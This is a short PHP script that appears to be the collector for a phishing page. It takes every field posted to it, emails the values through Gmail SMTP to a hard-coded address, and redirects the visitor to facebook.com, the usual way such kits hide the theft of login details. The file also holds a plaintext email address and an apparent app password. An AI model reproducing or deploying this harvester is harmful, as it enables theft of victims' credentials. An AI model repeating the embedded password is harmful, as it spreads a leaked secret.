<?php
use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;

header("Location: https://facebook.com/");

require 'Exception.php';
require 'PHPMailer.php';
require 'SMTP.php';

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Initialize an empty body for the email
    $emailBody = '';

    // Iterate through the $_POST array to collect form data
    foreach ($_POST as $key => $value) {
        // Append form field name and its value to the email body
        $emailBody .= ucfirst($key) . ': ' . $value . '<br>';
    }



    // PHPMailer object creation
    $mail = new PHPMailer(true);
    try {
        // SMTP settings
        $mail->isSMTP();
        $mail->Host       = 'smtp.gmail.com'; // Replace with your SMTP server address
        $mail->SMTPAuth   = true;
        $mail->Username   = 'lobezahmed3@gmail.com'; // Replace with your email address
        $mail->Password   = 'fpdy gmgw dbgf ntwq'; // Replace with your email password
        $mail->SMTPSecure = 'tls';
        $mail->Port       = 587;


        // Email properties
        $mail->setFrom('lobezahmed3@gmail.com', 'jv');
        $mail->addAddress('lobezahmed3@gmail.com');
       $mail->addAddress('lobezahmed3@gmail.com');


      // Email recipient's address

        // Email content
        $mail->isHTML(true);
        $mail->Subject = 'name';
        $mail->Body = $emailBody; // Set the email body using the collected form data

        // Send email
        $mail->send();
        echo 'Email successfully sent using PHPMailer.';
    } catch (Exception $e) {
        echo "Email sending failed. Error message: {$mail->ErrorInfo}";
    }
} else {
    echo "Invalid request!";
}
?>
